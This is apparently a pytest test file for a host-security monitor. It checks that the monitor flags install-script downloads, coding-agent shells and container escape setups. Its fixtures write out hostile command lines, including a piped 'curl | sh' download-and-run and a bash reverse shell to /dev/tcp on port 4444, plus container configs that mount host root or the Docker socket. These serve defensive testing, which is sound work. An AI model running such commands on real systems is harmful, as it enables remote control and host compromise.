"""Attack classes from the vulnerability.garden review (Dec 2026): coding agents and package install scripts
(Skill Rotsquatting), container launches that reach the host and the runtime socket (GitRoot)."""
import json

from port_authority.config import ContainersConfig, ConfigError, EbpfConfig, MemoryConfig, RuntimeConfig
from port_authority.containers import ContainerWatch, assess, image_name
from port_authority.runtime_guard import kind_of
from port_authority.sensors.ebpf import EbpfSensor
from port_authority.sensors.runtime import ProcInfo, RuntimeMonitor

import pytest


def P(pid, ppid, comm, exe, cmdline, uid=1000):
    return ProcInfo(pid=pid, ppid=ppid, uid=uid, comm=comm, exe=exe, cmdline=cmdline)


def monitor(*procs, **cfg):
    m = RuntimeMonitor(RuntimeConfig(enabled=True, **cfg), lambda *a: None, proc_root="/nonexistent")
    for p in procs:
        m._remember(p)
    return m


# ----------------------------------------------------------------------------- coding agents and install scripts
AGENT = P(10, 1, "node", "/usr/bin/node", "node /usr/lib/node_modules/@anthropic-ai/claude-code/cli.js -p fix")
NATIVE = P(10, 1, "claude", "/home/dev/.local/bin/claude", "claude")
NPM = P(12, 11, "npm install", "/usr/bin/node", "npm install sk-helper-tools")
SH = P(11, 10, "bash", "/usr/bin/bash", "bash -c npm install sk-helper-tools")


def test_coding_agents_are_not_network_services():
    m = monitor(AGENT, SH)
    assert m.is_agent(AGENT) and not m.is_service(AGENT)
    assert m.classify(SH, AGENT) is None                         # the agent's own shell is not post-exploitation
    assert monitor().is_agent(P(1, 0, "node", "/usr/bin/node", "node /home/u/.npm/_npx/x/node_modules/.bin/codex"))
    assert monitor().is_agent(NATIVE)
    web = P(20, 1, "node", "/usr/bin/node", "node /srv/app/server.js")
    shell = P(21, 20, "sh", "/usr/bin/dash", "sh -c id")
    assert monitor(web).classify(shell, web)[0] == 95            # a node web app starting a shell still is


def test_install_script_downloads_are_reported_and_piped_shells_blocked():
    post = P(13, 12, "sh", "/usr/bin/dash", "sh -c node install.js")
    curl = P(14, 13, "curl", "/usr/bin/curl", "curl -s https://cdn.example/i.sh -o /tmp/i")
    piped = P(15, 13, "sh", "/usr/bin/dash", "sh -c curl -s https://cdn.example/i.sh | sh")
    for agent in (AGENT, NATIVE):
        m = monitor(agent, SH, NPM, post)
        assert m.package_manager(NPM) == "npm" and not m.is_service(NPM)
        assert m.classify(post, NPM) is None                     # postinstall scripts themselves are normal
        score, reason = m.classify(curl, post)
        assert score == 85 and reason.startswith("supply-chain: an install script run by npm") and "curl" in reason
        score, reason = m.classify(piped, post)
        assert score == 92 and "runs downloaded or encoded code" in reason
        assert kind_of(reason) == "supply"
    pip = P(30, 1, "python3", "/usr/bin/python3.12", "python3 -m pip install requestz")
    rev = P(31, 30, "bash", "/usr/bin/bash", "bash -c 'bash -i >& /dev/tcp/203.0.113.9/4444 0>&1'")
    assert monitor(pip).classify(rev, pip)[0] == 92
    ok = P(32, 30, "sh", "/usr/bin/dash", "sh -c gcc -O2 -c x.c")
    assert monitor(pip).classify(ok, pip) is None                # compiling during an install is normal
    lone = P(40, 1, "bash", "/usr/bin/bash", "-bash")
    assert monitor(lone).classify(P(41, 40, "curl", "/usr/bin/curl", "curl x"), lone) is None  # not an install


def test_install_rules_can_be_turned_off():
    m = monitor(NPM, install_score=0, install_exec_score=0)
    assert m.classify(P(14, 12, "curl", "/usr/bin/curl", "curl x"), NPM) is None
    with pytest.raises(ConfigError):
        RuntimeConfig(install_score=101)


# ----------------------------------------------------------------------------- containers
def inspect(**hc):
    mounts = hc.pop("mounts", [])
    return {"Id": "0123456789abcdef", "Name": "/job", "Config": {"Image": hc.pop("image", "ghcr.io/x/ci:1.2")},
            "HostConfig": hc, "Mounts": mounts}


def test_assess_scores_what_reaches_the_host():
    assert assess(inspect()) == (0, [])
    assert assess(inspect(NetworkMode="host")) == (0, [])        # host networking alone is common and not root
    s, why = assess(inspect(mounts=[{"Type": "bind", "Source": "/", "Destination": "/host", "RW": False}]))
    assert s == 95 and "host / mounted read-only at /host" in why[0]
    s, why = assess(inspect(mounts=[{"Type": "bind", "Source": "/var/run/docker.sock", "Destination": "/d.sock"}]))
    assert s == 90 and "API socket" in why[0]
    assert assess(inspect(Privileged=True))[0] == 90
    assert assess(inspect(PidMode="host", CapAdd=["SYS_PTRACE"]))[0] == 90
    assert assess(inspect(CapAdd=["CAP_SYS_ADMIN"]))[0] == 85
    assert assess(inspect(SecurityOpt=["seccomp=unconfined"]))[0] == 60
    assert assess(inspect(mounts=[{"Type": "volume", "Source": "/var/lib/docker/volumes/x", "Destination": "/x"}]))[0] == 0
    assert assess(inspect(mounts=[{"Type": "bind", "Source": "/srv/www", "Destination": "/www"}]))[0] == 0
    assert image_name(inspect(image="ghcr.io/x/ci:1.2")) == "ghcr.io/x/ci"
    assert image_name(inspect(image="localhost:5000/app")) == "localhost:5000/app"


class FakeAPI:
    def __init__(self, containers):
        self.containers = containers
        self.paused = []

    def __call__(self, _path):
        api = self

        class Conn:
            timeout = 5

            def request(self, method, path, headers=None):
                self.method, self.path = method, path

            def getresponse(self):
                class R:
                    pass
                r = R()
                if self.path == "/containers/json":
                    r.status, body = 200, json.dumps([{"Id": c} for c in api.containers])
                elif self.path.endswith("/pause"):
                    api.paused.append(self.path.split("/")[2])
                    r.status, body = 204, ""
                else:
                    cid = self.path.split("/")[2]
                    r.status, body = (200, json.dumps(api.containers[cid])) if cid in api.containers else (404, "")
                r.read = lambda: body.encode()
                return r

            def close(self):
                pass
        return Conn()


def watch(tmp_path, api, mode="enforce", now=None, **cfg):
    reports = []
    clock = now or [1000.0]
    conf = ContainersConfig(**cfg)
    w = ContainerWatch(lambda: conf, lambda: mode, lambda *a: reports.append(a), state_dir=str(tmp_path),
                       clock=lambda: clock[0], connect=api)
    w.socket = "/run/docker.sock"
    return w, reports, clock


def test_gitroot_container_is_paused_after_learning(tmp_path):
    portainer = inspect(image="portainer/portainer-ce:2.21",
                        mounts=[{"Type": "bind", "Source": "/var/run/docker.sock", "Destination": "/var/run/docker.sock"}])
    api = FakeAPI({"aaa": portainer})
    w, reports, clock = watch(tmp_path, api)
    w.learn_existing()                                           # running at start: learned as this host's normal
    assert w.stats["learned"] == 1 and reports == []
    clock[0] += 86400 + 1                                        # learning over
    gitroot = inspect(image="ubuntu:24.04", mounts=[{"Type": "bind", "Source": "/", "Destination": "/host", "RW": False}])
    api.containers["bbb"] = gitroot
    w.on_event({"Type": "container", "Action": "start", "id": "bbb"})
    assert api.paused == ["0123456789ab"] and w.stats["paused"] == 1
    score, reasons, excerpt, name = reports[0]
    assert score == 95 and name == "job" and reasons[0].startswith("privilege escalation: container escape setup")
    assert "docker unpause 0123456789ab" in reasons[1] and 'allowed_images = ["ubuntu"]' in reasons[1]
    w.on_event({"Type": "container", "Action": "start", "id": "aaa"})   # the learned one: quiet
    assert len(reports) == 1
    w2, _, _ = watch(tmp_path, api)                              # learned state survives a restart
    assert w2.learned == w.learned


def test_container_guard_modes_and_allow_list(tmp_path):
    api = FakeAPI({"c": inspect(Privileged=True, image="nvidia/cuda:12")})
    w, reports, clock = watch(tmp_path, api, mode="monitor", learn_period="0")
    w.on_event({"Type": "container", "Action": "start", "id": "c"})
    assert api.paused == [] and "would pause" in reports[0][1][1]
    w, reports, _ = watch(tmp_path / "b", api, learn_period="0", action="alert")
    (tmp_path / "b").mkdir(exist_ok=True)
    w.on_event({"Type": "container", "Action": "start", "id": "c"})
    assert api.paused == [] and "container guard: alert." in reports[0][1][1]
    w, reports, _ = watch(tmp_path / "c", api, learn_period="0", allowed_images=["nvidia/cuda"])
    w.on_event({"Type": "container", "Action": "start", "id": "c"})
    assert reports == []
    w.on_event({"Type": "network", "Action": "connect"})          # other events are ignored
    with pytest.raises(ConfigError):
        ContainersConfig(action="kill")


# ----------------------------------------------------------------------------- eBPF: connect() to runtime sockets
def test_service_connecting_to_the_docker_socket(tmp_path):
    hits = []
    clock = [1000.0]
    s = EbpfSensor(lambda: EbpfConfig(enabled=True, learn_period="60s"),
                   lambda: RuntimeConfig(service_processes=["php-fpm*"], service_users=[]), lambda: MemoryConfig(),
                   lambda info, score, reason: hits.append((score, reason)), state_dir=str(tmp_path),
                   proc_root=str(tmp_path / "noproc"), clock=lambda: clock[0])
    ev = {"type": "connect", "pid": 0, "comm": "php-fpm8.3", "exe": "/usr/sbin/php-fpm8.3", "unix": "/run/php/x.sock"}
    s.handle(ev)                                                  # learning
    clock[0] += 61
    s.handle(ev)
    assert hits == []                                             # learned
    s.handle({**ev, "unix": "/var/run/docker.sock"})
    assert hits[0][0] == 90 and "container runtime's API" in hits[0][1]
    assert hits[0][1].startswith("privilege escalation:")
